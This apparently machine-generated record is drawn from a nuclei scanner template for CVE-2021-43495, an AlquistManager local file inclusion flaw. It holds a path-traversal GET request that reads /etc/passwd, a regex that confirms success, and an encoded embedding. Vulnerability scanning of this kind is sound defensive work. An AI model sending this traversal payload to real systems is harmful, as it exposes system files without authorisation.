# Slot: ebe8b1e5b87a10ef
## Domain
security/nuclei/high

## Invariant
AlquistManager Local File Inclusion

## Context
tags: cve2021, cve, lfi, alquist, alquistai, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2021/CVE-2021-43495.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/asd/../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or

## Embedding
4u7z8Rnc+wb09g4ECPsE+v0W/Or//Qz68hYD7gK//fDwCQr+/f/wDgAGAQ7v+goF/AUW9OsS8vsTDO8XBge8FucGAPj8F/T+CyEY+wwE+fYK/OPyAQ39Ehj7/fMX+tz0IAX8f+3xAP0PFOzvAggNCQraD+j6+fD5A/YXDBASCA0UFP8D9gYK/QT5Iuvz/ezwCCDhDPjj8RblFv8FEQv7EAXy+TLv2P0cDgIA/vj0+Q77EfgI+gYAEgHy8fX39dD2A/0G+Q34DN4kFAYV8Qjn6gL3BQkGBt4E8AgU8/QE7I0B7PPx5v4V7gMAD/7qBf8f/voR+PvoDgf2NQAN7wYSB/gL7u4TDgoKAP3iFfULAw/2+AoA/hjt1wQDAQr6+vUT/gTwKfwMBAP0+Af59PYBDwMICPgbAwgaDwT2//oS+pn+Iw/xBgrt8Rj2AvX6AREKBSLo+gVJBvoM+hMGCAQNGgcQDAUND/TsD+UD/97+BgX9B/3u+Q0ZDuv0BxX4CQ/u

## Metadata
- source: marked
- severity: high
